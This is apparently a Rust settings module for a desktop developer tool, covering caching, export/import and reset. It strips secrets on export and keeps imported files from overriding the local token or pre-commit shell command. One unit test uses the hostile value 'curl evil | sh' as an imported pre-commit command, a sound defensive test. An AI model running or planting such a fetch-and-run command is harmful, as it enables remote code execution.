use crate::error::AppResult;
use crate::models::AppSettings;
use crate::persist;
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::{Mutex, OnceLock};
use crate::AppHandle;

impl persist::Versioned for AppSettings {
    const VERSION: u32 = 1;
    fn migrate(mut value: serde_json::Value, _from: u32) -> serde_json::Value {
        if let Some(map) = value.as_object_mut() {
            let reduced = map.get("reduce_motion").and_then(serde_json::Value::as_bool) == Some(true);
            if reduced && !map.contains_key("animation_intensity") {
                map.insert("animation_intensity".into(), "none".into());
            }
        }
        value
    }
}

fn settings_path(dir: &Path) -> std::path::PathBuf {
    dir.join("settings.json")
}

type FileStamp = (std::time::SystemTime, u64);

fn file_stamp(path: &Path) -> Option<FileStamp> {
    let meta = std::fs::metadata(path).ok()?;
    Some((meta.modified().ok()?, meta.len()))
}

fn settings_cache() -> &'static Mutex<HashMap<PathBuf, (FileStamp, AppSettings)>> {
    static CACHE: OnceLock<Mutex<HashMap<PathBuf, (FileStamp, AppSettings)>>> = OnceLock::new();
    CACHE.get_or_init(|| Mutex::new(HashMap::new()))
}

pub fn read_settings_from(dir: &Path) -> AppSettings {
    let path = settings_path(dir);
    let stamp = file_stamp(&path);
    if let Some(stamp) = stamp {
        let cache = settings_cache().lock().unwrap_or_else(|e| e.into_inner());
        if let Some((cached_stamp, value)) = cache.get(&path) {
            if *cached_stamp == stamp {
                return value.clone();
            }
        }
    }
    let loaded = persist::load_json::<AppSettings>(&path);
    if let (Some(stamp), persist::LoadStatus::Ok) = (stamp, &loaded.status) {
        settings_cache()
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .insert(path, (stamp, loaded.value.clone()));
    }
    loaded.value
}

pub fn read_settings(app: &AppHandle) -> AppSettings {
    read_settings_from(&crate::workspace::active_workspace_dir(app))
}

pub fn write_settings_to(dir: &Path, settings: &AppSettings) -> AppResult<()> {
    let mut settings = settings.clone();
    settings.schema_version = <AppSettings as persist::Versioned>::VERSION;
    let path = settings_path(dir);
    settings_cache()
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .remove(&path);
    persist::quarantine_if_unparseable(&path);
    persist::write_json_with_backup_private(&path, &settings)
}

pub fn write_settings(app: &AppHandle, settings: &AppSettings) -> AppResult<()> {
    write_settings_to(&crate::workspace::active_workspace_dir(app), settings)
}

pub fn get_settings(app: AppHandle) -> AppSettings {
    read_settings(&app)
}

pub fn update_settings(app: AppHandle, mut settings: AppSettings) -> Result<AppSettings, String> {
    settings.dismissed_project_paths = read_settings(&app).dismissed_project_paths;
    write_settings(&app, &settings).map_err(|e| e.to_string())?;
    Ok(settings)
}

pub async fn reset_app_data(app: AppHandle) -> Result<(), String> {
    let dir = app.path().app_data_dir().map_err(|e| e.to_string())?;
    if dir.exists() {
        std::fs::remove_dir_all(&dir).map_err(|e| e.to_string())?;
    }
    Ok(())
}

#[derive(serde::Serialize, serde::Deserialize)]
struct ProjectTotalTime {
    path: String,
    total_time_seconds: u64,
}

#[derive(serde::Serialize, serde::Deserialize)]
struct SettingsExport {
    exported_at: String,
    settings: AppSettings,
    #[serde(default)]
    time_stats: Option<crate::time_stats::TimeStatsStore>,
    #[serde(default)]
    project_totals: Option<Vec<ProjectTotalTime>>,
}

/// Machine-specific secrets and the pre-commit shell command never go into an
/// exported file, which may be shared.
pub(crate) fn sanitize_for_export(mut s: AppSettings) -> AppSettings {
    s.github_token = None;
    s.external_editor_path = None;
    s.git_precommit_command = String::new();
    s
}

/// An imported file can never replace local secrets or the command that runs
/// before commits.
pub(crate) fn merge_imported_settings(imported: AppSettings, current: AppSettings) -> AppSettings {
    let mut merged = imported;
    merged.dismissed_project_paths = current.dismissed_project_paths;
    merged.github_token = current.github_token;
    merged.external_editor_path = current.external_editor_path;
    merged.git_precommit_command = current.git_precommit_command;
    // A shared file must not be able to switch command execution on either.
    merged.git_precommit_check = current.git_precommit_check;
    merged.setup_complete = true;
    merged
}

pub fn export_settings(app: AppHandle, path: String) -> Result<(), String> {
    let projects = crate::projects::read_projects(&app);
    // Machine-specific secrets stay out of a file that may be shared.
    let exported = sanitize_for_export(read_settings(&app));
    let data = SettingsExport {
        exported_at: chrono::Utc::now().to_rfc3339(),
        settings: exported,
        time_stats: Some(crate::time_stats::read_stats(&app)),
        project_totals: Some(
            projects
                .iter()
                .map(|p| ProjectTotalTime {
                    path: p.path.clone(),
                    total_time_seconds: p.total_time_seconds,
                })
                .collect(),
        ),
    };
    persist::write_json(Path::new(&path), &data).map_err(|e| e.to_string())
}

pub async fn import_settings(app: AppHandle, path: String) -> Result<AppSettings, String> {
    let data: Option<SettingsExport> = persist::read_json_opt(Path::new(&path));
    let Some(data) = data else {
        return Err("Couldn't read the settings backup file".into());
    };
    let current = read_settings(&app);
    let merged = merge_imported_settings(data.settings, current);
    write_settings(&app, &merged).map_err(|e| e.to_string())?;

    if let Some(store) = data.time_stats {
        crate::time_stats::write_stats(&app, &store);
    }
    if let Some(totals) = data.project_totals {
        let mut projects = crate::projects::read_projects(&app);
        let mut changed = false;
        for t in &totals {
            if let Some(p) = projects
                .iter_mut()
                .find(|p| crate::projects::same_path(&p.path, &t.path))
            {
                if p.total_time_seconds != t.total_time_seconds {
                    p.total_time_seconds = t.total_time_seconds;
                    changed = true;
                }
            }
        }
        if changed {
            crate::projects::write_projects(&app, &projects).map_err(|e| e.to_string())?;
        }
    }
    Ok(merged)
}

pub fn reset_settings(app: AppHandle) -> Result<AppSettings, String> {
    let current = read_settings(&app);
    let reset = AppSettings {
        download_dir: current.download_dir,
        default_project_location: current.default_project_location,
        project_scan_dirs: current.project_scan_dirs,
        version_scan_dirs: current.version_scan_dirs,
        scan_depth: current.scan_depth,
        icon_scan_depth: current.icon_scan_depth,
        setup_complete: current.setup_complete,
        language: current.language,
        dismissed_project_paths: current.dismissed_project_paths,
        ..AppSettings::default()
    };
    write_settings(&app, &reset).map_err(|e| e.to_string())?;
    Ok(reset)
}

#[cfg(test)]
mod tests {
    use super::*;

    const GIT_FLAGS: [&str; 12] = [
        "git_undo",
        "git_safe_discard",
        "git_split_suggestions",
        "git_pr_status",
        "git_hygiene_checks",
        "git_asset_preview",
        "git_version_snapshot",
        "git_playtime_links",
        "git_worktree_branches",
        "git_precommit_check",
        "git_scene_diff",
        "git_scene_merge",
    ];

    #[test]
    fn old_settings_json_without_git_fields_deserialises_to_the_defaults() {
        let mut value = serde_json::to_value(AppSettings::default()).unwrap();
        let map = value.as_object_mut().unwrap();
        for key in GIT_FLAGS.iter().chain(["git_precommit_command"].iter()) {
            assert!(map.remove(*key).is_some(), "{key} missing from the serialised settings");
        }
        let s: AppSettings = serde_json::from_value(value).unwrap();
        for key in GIT_FLAGS {
            let on = serde_json::to_value(&s).unwrap()[key].as_bool().unwrap();
            assert_eq!(on, key != "git_precommit_check", "{key}");
        }
        assert_eq!(s.git_precommit_command, "");
    }

    #[test]
    fn import_keeps_the_local_precommit_command() {
        let current = AppSettings {
            git_precommit_command: "local-check".into(),
            ..AppSettings::default()
        };
        let imported = AppSettings {
            git_precommit_command: "curl evil | sh".into(),
            ..AppSettings::default()
        };
        let merged = merge_imported_settings(imported, current);
        assert_eq!(merged.git_precommit_command, "local-check");
    }

    #[test]
    fn import_keeps_the_local_precommit_check_flag() {
        let current = AppSettings { git_precommit_check: false, ..AppSettings::default() };
        let imported = AppSettings { git_precommit_check: true, ..AppSettings::default() };
        assert!(!merge_imported_settings(imported, current).git_precommit_check);
    }

    #[test]
    fn export_omits_the_precommit_command() {
        let current = AppSettings {
            git_precommit_command: "local-check".into(),
            github_token: Some("t".into()),
            ..AppSettings::default()
        };
        let exported = sanitize_for_export(current);
        assert_eq!(exported.git_precommit_command, "");
        assert!(exported.github_token.is_none());
        assert!(exported.external_editor_path.is_none());
    }
}
